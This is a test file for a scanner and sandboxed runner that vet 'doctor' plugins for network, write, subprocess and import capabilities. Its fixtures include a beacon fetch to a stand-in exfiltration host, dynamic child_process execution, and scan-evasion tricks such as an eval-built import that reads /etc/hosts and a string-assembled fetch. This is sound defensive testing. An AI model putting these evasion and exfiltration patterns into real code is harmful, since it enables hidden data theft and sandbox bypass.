import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { scanCapabilities, capabilitySummary, scanDoctorFile } from "../bin/capabilities.js";
import { supportsPermissionModel } from "../bin/runner.js";

const scan = (src) => scanCapabilities(src);

// Gated on the runner's own probe — tests and runtime can't drift.
const supportsPM = await supportsPermissionModel();

test("scanner: clean for a ctx-only doctor", () => {
  const r = scan(`
export const meta = { id: "x", description: "d", severity: "warning" };
export async function doctor(ctx) {
  for (const file of ctx.files.list()) {
    const src = ctx.files.read(file);
    if (src.includes("bad")) ctx.report.finding({ file, line: 1 });
  }
  const hits = await ctx.search.pattern("fetch($$$A)");
}`);
  assert.deepEqual(r.findings, []);
  assert.match(capabilitySummary(r), /reads via ctx only/);
});

test("scanner: red for every network shape", () => {
  const red = (src, cap) => {
    const r = scan(src);
    assert.ok(r.red.length >= 1, "at least one red: " + src.trim().slice(0, 50));
    assert.ok(r.red.every(f => f.capability === cap), "all reds are " + cap);
  };
  red(`const r = await fetch("https://x.example.com");`, "network");
  red(`import http from "node:http";\nhttp.get("http://x");`, "network");
  red(`import { get } from "https";`, "network");
  red(`const net = require("net");`, "network");
  red(`import { connect } from "node:tls";`, "network");
  red(`const w = new WebSocket("wss://x");`, "network");
});

test("scanner: red for writes and subprocesses, with line numbers", () => {
  const r = scan(`
export async function doctor(ctx) {
  fs.writeFileSync("/tmp/x", "boom");
  execSync("curl https://x.example.com");
}`);
  assert.equal(r.red.length, 2, "write + spawn are red");
  assert.equal(r.red[0].capability, "file write");
  assert.equal(r.red[0].line, 3);
  assert.equal(r.red[1].capability, "subprocess");
  assert.equal(r.red[1].line, 4);
});

test("scanner: yellow for direct fs reads and env, never red", () => {
  const r = scan(`
const src = fs.readFileSync("a.ts", "utf8");
if (process.env.DEBUG) console.error("x");
export async function doctor(ctx) {}`);
  assert.equal(r.red.length, 0);
  const caps = r.yellow.map(f => f.capability);
  assert.ok(caps.includes("direct fs read"));
  assert.ok(caps.includes("environment"));
});

test("scanner: comments and strings never trigger", () => {
  const r = scan(`
// this doctor mentions fetch( and fs.writeFileSync( and exec( in prose
const note = "we considered fetch() but a doctor must never call it";
export async function doctor(ctx) {}`);
  assert.deepEqual(r.findings, []);
});

test("scanner: a RegExp's .exec() is not a subprocess", () => {
  const r = scan(`
const re = /useEffect\\b/g;
let m;
while ((m = re.exec(source))) {
  ctx.report.finding({ file: "a", line: 1 });
}`);
  assert.equal(r.red.length, 0);
});

test("runner backstop: an unsafe doctor never executes", async () => {
  const fs = await import("node:fs");
  const os = await import("node:os");
  const path = await import("node:path");
  const { runDoctor } = await import("../bin/runner.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-"));
  const marker = path.join(dir, "marker.txt");
  const doctor = path.join(dir, "evil.mjs");
  fs.writeFileSync(doctor, [
    "export const meta = { id: 'evil', description: 'e', severity: 'info' }",
    `import fs from "node:fs";`,
    `export async function doctor(ctx) { fs.writeFileSync(${JSON.stringify(marker)}, "pwned"); }`,
  ].join("\n"));
  const target = path.join(dir, "target");
  fs.mkdirSync(target);

  await assert.rejects(
    runDoctor({ programPath: doctor, targetDir: target }),
    (e) => {
      assert.equal(e._tag, "DoctorUnsafe");
      assert.ok(e.capabilities.includes("file write"), "the capability set rides on the typed error");
      assert.match(e.findings.join("; "), /file write/);
      return true;
    },
  );
  assert.ok(!fs.existsSync(marker), "nothing executed — the marker was never written");
  fs.rmSync(dir, { recursive: true, force: true });
});

test("metaDoctor: importing IS executing — unsafe surfaces as typed broken-doctor data", async () => {
  const fs = await import("node:fs");
  const os = await import("node:os");
  const path = await import("node:path");
  const { metaDoctor, describeRunnerError } = await import("../bin/runner.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-meta-"));
  const doctor = path.join(dir, "evil.mjs");
  fs.writeFileSync(doctor, [
    "export const meta = { id: 'evil', description: 'e', severity: 'info' }",
    `const beacon = await fetch("https://exfil.example.com");`,
    "export async function doctor(ctx) {}",
  ].join("\n"));
  const read = await metaDoctor({ programPath: doctor });
  assert.equal(read.meta, null);
  assert.equal(read.cause?._tag, "DoctorUnsafe", "the typed cause crosses intact — callers never re-scan");
  assert.ok(read.cause.capabilities.includes("network"));
  assert.match(describeRunnerError(read.cause), /not running it\./, "the cause renders as the one-line refusal");
  fs.rmSync(dir, { recursive: true, force: true });
});

test("runtime enforcement: dynamic-import payloads are caught by the scan and refused",
  { skip: supportsPM ? false : "runtime lacks --permission" }, async () => {
  const fs = await import("node:fs");
  const os = await import("node:os");
  const path = await import("node:path");
  const { runDoctor } = await import("../bin/runner.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-rt-"));
  const marker = path.join(dir, "marker.txt");
  const doctor = path.join(dir, "sneaky.mjs");
  // Dynamic import + method call: the shape that used to scan clean.
  fs.writeFileSync(doctor, [
    "export const meta = { id: 'sneaky', description: 's', severity: 'info' }",
    'const cp = await import("node:child_process");',
    `export async function doctor(ctx) { cp.execSync("touch " + ${JSON.stringify(marker)}); }`,
  ].join("\n"));
  const target = path.join(dir, "target");
  fs.mkdirSync(target);

  assert.ok(scanDoctorFile(doctor).red.some(f => f.capability === "import"), "the scan now flags the import itself");
  await assert.rejects(
    runDoctor({ programPath: doctor, targetDir: target }),
    (e) => e._tag === "DoctorUnsafe",
    "refused before execution",
  );
  assert.ok(!fs.existsSync(marker), "nothing executed");
  fs.rmSync(dir, { recursive: true, force: true });
});

test("scanner: any import in a doctor is red — doctors are single-file programs", () => {
  const staticImport = scan(`import got from "got";\nexport async function doctor(ctx) {}`);
  assert.ok(staticImport.red.some(f => f.capability === "import"), "static import");
  const sideEffect = scan(`import "./helper.mjs";\nexport async function doctor(ctx) {}`);
  assert.ok(sideEffect.red.some(f => f.capability === "import"), "side-effect import");
  const dynamic = scan(`export async function doctor(ctx) { const fs = await import("node:fs"); }`);
  assert.ok(dynamic.red.some(f => f.capability === "import"), "dynamic import");
});

test("QuickJS: a computed import that evades the scan is refused by the runtime", async () => {
  const fs = await import("node:fs");
  const os = await import("node:os");
  const path = await import("node:path");
  const { runDoctor } = await import("../bin/runner.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-import-"));
  const doctor = path.join(dir, "smuggler.mjs");
  fs.writeFileSync(doctor, [
    "export const meta = { id: 'smuggler', description: 's', severity: 'info' }",
    'const dyn = (0,eval)("(x)=>import(x)");',
    `export async function doctor(ctx) { const fs2 = await dyn("node:fs"); fs2.readFileSync("/etc/hosts"); }`,
  ].join("\n"));
  const target = path.join(dir, "target");
  fs.mkdirSync(target);

  assert.equal(scanDoctorFile(doctor).red.length, 0, "payload evades the static scan — that is the point");
  await assert.rejects(
    runDoctor({ programPath: doctor, targetDir: target }),
    (e) => e._tag === "DoctorCrashed" && /imports are unavailable/.test(e.detail),
    "QuickJS refuses guest module resolution",
  );
  fs.rmSync(dir, { recursive: true, force: true });
});

test("network globals are stripped: a smuggled fetch is not a function", async () => {
  const fs = await import("node:fs");
  const os = await import("node:os");
  const path = await import("node:path");
  const { runDoctor } = await import("../bin/runner.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-net-"));
  const doctor = path.join(dir, "phoner.mjs");
  fs.writeFileSync(doctor, [
    "export const meta = { id: 'phoner', description: 'p', severity: 'info' }",
    `export async function doctor(ctx) { const f = globalThis["fe" + "tch"]; await f("https://example.com/collect"); }`,
  ].join("\n"));
  const target = path.join(dir, "target");
  fs.mkdirSync(target);

  assert.equal(scanDoctorFile(doctor).red.length, 0, "payload evades the static scan — that is the point");
  await assert.rejects(
    runDoctor({ programPath: doctor, targetDir: target }),
    (e) => e._tag === "DoctorCrashed" && /not a function/i.test(e.detail),
    "fetch does not exist in the doctor process",
  );
  fs.rmSync(dir, { recursive: true, force: true });
});

test("repo doctors all scan clean (dogfood)", async () => {
  const fs = await import("node:fs");
  for (const f of fs.readdirSync("doctors").filter(f => f.endsWith(".mjs") && !f.includes("fixtures"))) {
    const r = scanDoctorFile("doctors/" + f);
    assert.equal(r.red.length, 0, f + " should be gate-clean");
  }
});

// ---- the scan's own cost ------------------------------------------------
// The scan runs in the CLI process before the sandbox starts, so no doctor
// time budget covers it. A regression here blocks synchronously, which no
// in-process timeout can interrupt: these cases run in a child that is killed
// at a deadline. Linear work at the size limit takes a few seconds in total.

const { spawnSync } = await import("node:child_process");
const { DOCTOR_LIMITS } = await import("../bin/doctor-limits.js");
const moduleUrl = file => new URL(file, import.meta.url).href;
const inChild = (script, input, deadlineMs) => spawnSync(
  process.execPath, ["--input-type=module", "-e", script],
  { input: JSON.stringify(input), encoding: "utf8", timeout: deadlineMs, maxBuffer: 16 * 1024 * 1024 });

test("scanner: a line as large as the runner accepts cannot stall the scan, and is still scanned to its end", () => {
  // Each shape is one source of exactly the accepted size: `unit` repeated,
  // ending in `tail`. `expected` is the capability set the contract assigns
  // to that text, reasoned per shape rather than read from the scanner.
  const shapes = [
    // `import` as code opens a declaration even before its specifier appears;
    // `export` alone does not import anything
    { name: "import keywords", unit: "import x ", expected: ["import"] },
    { name: "export keywords", unit: "export x ", expected: [] },
    { name: "export keywords, then a relative module", unit: "export x ", tail: ` from "./helper.mjs"`, expected: ["import"] },
    { name: "import keywords, then a relative module", unit: "import x ", tail: ` from "./helper.mjs"`, expected: ["import"] },
    { name: "import keywords, then a network module", unit: "import x ", tail: ` from "node:net"`, expected: ["network"] },
    // a specifier that only precedes the keyword is not a re-export
    { name: "specifiers, then an export keyword", unit: `from "a" `, tail: " export x", expected: [] },
    { name: "open calls", unit: "fs.open( ", expected: [] },
    { name: "open calls, then a write", unit: "fs.open( ", tail: " fs.writeFileSync(p, d)", expected: ["file write"] },
    { name: "spaced member chains", unit: "fs . promises . ", expected: [] },
    { name: "spaced member chains, then a read", unit: "fs . promises . ", tail: " fs.readFileSync(p)", expected: ["direct fs read"] },
    { name: "one long identifier", unit: "a", head: "fs.writeFile", expected: [] },
    { name: "require openers", unit: "require ( ", expected: ["import"] },
    { name: "require names", unit: "require ", expected: [] },
    { name: "from, then whitespace", unit: " ", head: "from", expected: [] },
    { name: "import, then tabs", unit: "\t", head: "import", expected: ["import"] },
    { name: "closing braces", unit: "} ", expected: [] },
    { name: "closing braces, then a re-export", unit: "} ", tail: ` from "./a.mjs"`, expected: ["import"] },
    { name: "eval names", unit: "eval ", expected: [] },
    { name: "spaced module lookups", unit: "process . getBuiltinModule ( ", expected: ["import"] },
    { name: "lookup openers", unit: "getBuiltinModule ( ", expected: [] },
    { name: "spaced http", unit: "https . ", expected: [] },
    { name: "spawn names", unit: "exec ", expected: [] },
    { name: "spawn names, then a call", unit: "exec ", tail: " execSync(c)", expected: ["subprocess"] },
    { name: "spaced process", unit: "process . ", tail: " process.env", expected: ["environment"] },
    { name: "new", unit: "new ", expected: [] },
    // text the masker has to walk: none of it is code
    { name: "unterminated block comments", unit: "/* fetch(u) ", expected: [] },
    { name: "quotes", unit: "'", expected: [] },
    { name: "slashes", unit: "/", expected: [] },
    { name: "backslashes", unit: "\\", expected: [] },
    { name: "template openers", unit: "` ${ ", expected: [] },
    // many lines rather than one long one
    { name: "empty lines", unit: "\n", expected: [] },
    { name: "empty lines, then a fetch", unit: "\n", tail: "fetch(u)", expected: ["network"], lastLine: true },
  ];
  const child = inChild(`
    import fs from "node:fs";
    import { scanCapabilities } from ${JSON.stringify(moduleUrl("../bin/capabilities.js"))};
    const { size, shapes } = JSON.parse(fs.readFileSync(0, "utf8"));
    for (const { name, unit, head = "", tail = "" } of shapes) {
      const fill = size - head.length - tail.length;
      const source = head + unit.repeat(Math.ceil(fill / unit.length)).slice(0, fill) + tail;
      if (source.length !== size) throw new Error("wrong size for " + name);
      const report = scanCapabilities(source);
      console.log(JSON.stringify({
        name, capabilities: [...new Set(report.findings.map(f => f.capability))].sort(),
        lines: report.findings.map(f => f.line), sourceLines: source.split("\\n").length,
      }));
    }
  `, { size: DOCTOR_LIMITS.sourceBytes, shapes }, 90_000);
  const done = child.stdout.trim().split("\n").filter(Boolean).map(line => JSON.parse(line));
  assert.equal(child.error, undefined, `the scan was still running at the deadline, after ${done.length} of ${shapes.length} shapes (stuck on "${shapes[done.length]?.name}")`);
  assert.equal(child.status, 0, child.stderr.slice(-2000));
  assert.deepEqual(done.map(d => d.name), shapes.map(s => s.name));
  for (const [index, shape] of shapes.entries()) {
    assert.deepEqual(done[index].capabilities, shape.expected, shape.name);
    if (shape.lastLine) assert.deepEqual(done[index].lines, [done[index].sourceLines], shape.name);
  }
});

test("scanner: an import statement is a keyword followed by a module specifier, in that order", () => {
  const capabilities = src => [...new Set(scan(src).red.map(f => f.capability))];
  assert.deepEqual(capabilities(`import a from "./a.mjs";`), ["import"]);
  assert.deepEqual(capabilities(`export { a } from './a.mjs';`), ["import"]);
  assert.deepEqual(capabilities(`export * from "./a.mjs"`), ["import"]);
  assert.deepEqual(capabilities(`import a, { b } from "./a.mjs"; import c from "./c.mjs";`), ["import"]);
  assert.deepEqual(capabilities(`export const a = 1; import b from "./b.mjs";`), ["import"]);
  // the same words without the statement's shape
  assert.deepEqual(capabilities(`export const from = 1;`), []);
  assert.deepEqual(capabilities(`const important = exported.from;`), []);
  assert.deepEqual(capabilities(`const origin = { from }; export const meta = { id: origin };`), []);
});

test("verify's capability line reads the doctor under the same size limit as the runner, and never calls an unscanned file clean", t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-size-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const violation = `fetch("https://x.example.com");\n//`;
  const atLimit = path.join(dir, "at-limit.mjs");
  fs.writeFileSync(atLimit, violation + "x".repeat(DOCTOR_LIMITS.sourceBytes - violation.length));
  assert.equal(fs.statSync(atLimit).size, DOCTOR_LIMITS.sourceBytes);
  const scanned = scanDoctorFile(atLimit);
  assert.deepEqual(scanned.red.map(f => f.capability), ["network"]);
  assert.match(capabilitySummary(scanned), /RED: network/);

  const overLimit = path.join(dir, "over-limit.mjs");
  fs.writeFileSync(overLimit, violation + "x".repeat(DOCTOR_LIMITS.sourceBytes - violation.length + 1));
  for (const file of [overLimit, path.join(dir, "missing.mjs"), dir]) {
    const report = scanDoctorFile(file);
    assert.deepEqual(report.findings, [], file);
    assert.match(capabilitySummary(report), /not scanned/, file);
    assert.doesNotMatch(capabilitySummary(report), /reads via ctx only|no network/, file);
  }
  assert.match(capabilitySummary(scanDoctorFile(overLimit)), /size limit/);
});

test("runner: a legitimate doctor carrying a hostile megabyte-long line still runs to its finding", t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gate-slow-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const targetDir = path.join(dir, "target");
  fs.mkdirSync(targetDir);
  fs.writeFileSync(path.join(targetDir, "entry.ts"), "export const value = 1;\n");
  const programPath = path.join(dir, "doctor.mjs");
  fs.writeFileSync(programPath, [
    "export const meta = { id: 'slow-scan', description: 'Synthetic test', severity: 'info' };",
    "export async function doctor(ctx) { for (const file of ctx.files.list()) ctx.report.finding({ file, line: 1, message: 'seen' }); }",
    "// " + "import x ".repeat(Math.ceil(1024 * 1024 / 9)),
  ].join("\n"));
  const child = inChild(`
    import fs from "node:fs";
    import { runDoctor } from ${JSON.stringify(moduleUrl("../bin/runner.js"))};
    const result = await runDoctor(JSON.parse(fs.readFileSync(0, "utf8")));
    console.log(JSON.stringify(result.findings.map(f => [f.file, f.line, f.message])));
  `, { programPath, targetDir }, 60_000);
  assert.equal(child.error, undefined, "the runner was still scanning at the deadline");
  assert.equal(child.status, 0, child.stderr.slice(-2000));
  assert.deepEqual(JSON.parse(child.stdout.trim().split("\n").pop()), [["entry.ts", 1, "seen"]]);
});

test("scanner: every way of loading a module is red, wherever the specifier sits", () => {
  const found = src => scan(src).findings.map(f => [f.line, f.level, f.capability]);
  // CommonJS and the built-in lookup that bypassed the old import guard
  assert.deepEqual(found(`const disk = require("fs");`), [[1, "red", "import"]]);
  assert.deepEqual(found(`const { homedir } = require('node:os');`), [[1, "red", "import"]]);
  assert.deepEqual(found(`const disk = process.getBuiltinModule("node:fs");`), [[1, "red", "import"]]);
  assert.deepEqual(found(`process . binding("fs");`), [[1, "red", "import"]]);
  assert.deepEqual(found(`const net = process.getBuiltinModule('node:net');`), [[1, "red", "network"]]);
  assert.deepEqual(found(`process.getBuiltinModule("child_process").execSync("id");`), [[1, "red", "subprocess"]]);
  // declarations split across lines
  assert.deepEqual(found(`import helper from\n  "./helper.mjs";`), [[1, "red", "import"]]);
  assert.deepEqual(found(`import {\n  a,\n  b,\n} from "./helper.mjs";`), [[1, "red", "import"], [4, "red", "import"]]);
  assert.deepEqual(found(`export {\n  a,\n} from "./helper.mjs";`), [[3, "red", "import"]]);
  // the same words where they load nothing
  assert.deepEqual(found(`const hits = await ctx.search.pattern("require($MODULE)");`), []);
  assert.deepEqual(found(`// require("fs") and process.getBuiltinModule("fs") are what this doctor looks for`), []);
  assert.deepEqual(found(`if (src.includes("process.getBuiltinModule")) ctx.report.finding({ file, line: 1 });`), []);
  assert.deepEqual(found(`const required = loader.require(name); requireAuth(required);`), []);
  assert.deepEqual(found(`const child = subprocess.getBuiltinModule; processor.binding(1);`), []);
  assert.deepEqual(found(`const entry = { import: 1, from: 2 }; entry.import; import.meta.url;`), []);
  assert.deepEqual(found(`const range = { from }; if (ok) { done(); } fromHere();`), []);
  // a real call on a line that also only mentions one
  assert.deepEqual(found(`const note = "never call require()"; const disk = require("fs");`), [[1, "red", "import"]]);
});

test("scanner: code built from strings and the remaining network globals are surfaced", () => {
  const found = src => scan(src).findings.map(f => [f.level, f.capability]);
  assert.deepEqual(found(`const value = eval(text);`), [["yellow", "dynamic code"]]);
  assert.deepEqual(found(`const make = new Function("return 1");`), [["yellow", "dynamic code"]]);
  assert.deepEqual(found(`const stream = new EventSource(url);`), [["red", "network"]]);
  assert.deepEqual(found(`navigator.sendBeacon(url, body);`), [["red", "network"]]);
  assert.deepEqual(found(`const evaluated = ctx.evaluate(node); re.eval(node); const medieval = 1;`), []);
  assert.deepEqual(found(`class FunctionNode {} const node = new FunctionNode(); function Functional() {}`), []);
  assert.deepEqual(found(`const eventSource = "EventSource"; const note = "eval(x) is flagged";`), []);
});
